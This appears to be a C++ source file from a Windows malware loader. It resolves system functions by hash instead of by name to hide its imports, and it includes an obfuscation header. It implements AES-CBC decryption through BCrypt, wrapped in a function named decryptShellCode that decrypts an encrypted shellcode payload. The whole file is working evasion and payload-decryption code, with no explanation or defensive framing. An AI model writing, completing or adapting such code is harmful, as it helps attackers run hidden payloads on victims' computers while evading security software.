#include <windows.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <stdint.h>

#include "Utils/obfuscate.h"
#include "crypto.h"
#include "crt/vector.h"
#include "crt/Mystring.h"
#include "mymemory.h"
#include "api_resolver/resolver.h"

static PVOID EnsureModuleLoaded(DWORD moduleHash) {
    PVOID base = GetModuleBaseByHash(moduleHash, false);
    if (base) return base;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return nullptr;

    typedef HMODULE (WINAPI *pLoadLibraryW)(LPCWSTR);
    pLoadLibraryW MyLoadLibraryW =
        (pLoadLibraryW)GetExportByHash(k32, H_LOADLIBRARYW);
    if (!MyLoadLibraryW) return nullptr;

    if (moduleHash == H_CRYPT32_DLL) return (PVOID)MyLoadLibraryW(L"crypt32.dll");
    if (moduleHash == H_BCRYPT_DLL)  return (PVOID)MyLoadLibraryW(L"bcrypt.dll");
    return nullptr;
}

static BYTE* vec_data(Vector<BYTE>& v) {
    return v.empty() ? nullptr : &v[0];
}
static const BYTE* vec_data(const Vector<BYTE>& v) {
    return v.empty() ? nullptr : &v[0];
}

 

Vector<BYTE> removePkcs7Padding(const Vector<BYTE>& data) {
    if (data.empty()) return data;
    BYTE paddingLen = data[data.size() - 1];
    
    if (paddingLen == 0 || paddingLen > 16 || paddingLen > data.size()) {
        return data; 
    }
    
    for (usize i = data.size() - paddingLen; i < data.size(); ++i) {
        if (data[i] != paddingLen) {
            return data;
        }
    }
    
    usize newSize = data.size() - paddingLen;
    Vector<BYTE> unpadded(newSize);
    for (usize i = 0; i < newSize; ++i) {
        unpadded[i] = data[i];
    }
    return unpadded;
}

Vector<BYTE> aesCbcDecrypt(
    const Vector<BYTE>& key,
    const Vector<BYTE>& iv,
    const Vector<BYTE>& ciphertext)
{
    Vector<BYTE> empty;

    if (key.size() != 32 || iv.size() != 16) {
        return empty;
    }
    if (ciphertext.empty() || ciphertext.size() % 16 != 0) {
        return empty;
    }

    PVOID bcrypt = EnsureModuleLoaded(H_BCRYPT_DLL);
    if (!bcrypt) return empty;

    pBCryptOpenAlgorithmProvider  MyOpen    = (pBCryptOpenAlgorithmProvider)  GetExportByHash(bcrypt, H_BCRYPTOPENALGORITHMPROVIDER);
    pBCryptCloseAlgorithmProvider MyClose   = (pBCryptCloseAlgorithmProvider) GetExportByHash(bcrypt, H_BCRYPTCLOSEALGORITHMPROVIDER);
    pBCryptSetProperty            MySetProp = (pBCryptSetProperty)            GetExportByHash(bcrypt, H_BCRYPTSETPROPERTY);
    pBCryptGenerateSymmetricKey   MyGenKey  = (pBCryptGenerateSymmetricKey)   GetExportByHash(bcrypt, H_BCRYPTGENERATESYMMETRICKEY);
    pBCryptDestroyKey             MyDestroy = (pBCryptDestroyKey)             GetExportByHash(bcrypt, H_BCRYPTDESTROYKEY);
    pBCryptDecrypt                MyDecrypt = (pBCryptDecrypt)                GetExportByHash(bcrypt, H_BCRYPTDECRYPT);

    if (!MyOpen || !MyClose || !MySetProp || !MyGenKey || !MyDestroy || !MyDecrypt)
        return empty;

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;

    NTSTATUS st = MyOpen(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (st != 0) return empty;

    st = MySetProp(hAlg, BCRYPT_CHAINING_MODE,
                   (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                   sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    if (st != 0) {
        MyClose(hAlg, 0);
        return empty;
    }

    st = MyGenKey(hAlg, &hKey, NULL, 0,
                  (PUCHAR)vec_data(key), (ULONG)key.size(), 0);
    if (st != 0) {
        MyClose(hAlg, 0);
        return empty;
    }

    Vector<BYTE> ivCopy(iv);
    Vector<BYTE> result(ciphertext.size());
    ULONG cbResult = 0;

    st = MyDecrypt(
        hKey,
        (PUCHAR)vec_data(ciphertext), (ULONG)ciphertext.size(),
        NULL,
        (PUCHAR)vec_data(ivCopy), (ULONG)ivCopy.size(),
        (PUCHAR)vec_data(result), (ULONG)result.size(),
        &cbResult, 0);

    MyDestroy(hKey);
    MyClose(hAlg, 0);

    if (st != 0) {
        return empty;
    }

    if (cbResult < result.size()) {
        Vector<BYTE> trimmed((usize)cbResult);
        for (usize i = 0; i < (usize)cbResult; ++i)
            trimmed[i] = result[i];
        return removePkcs7Padding(trimmed);
    }
    return removePkcs7Padding(result);
}

Vector<BYTE> decryptShellCode(
    const Vector<BYTE>& key,
    const Vector<BYTE>& iv,
    const Vector<BYTE>& blob)
{
    return aesCbcDecrypt(key, iv, blob);
}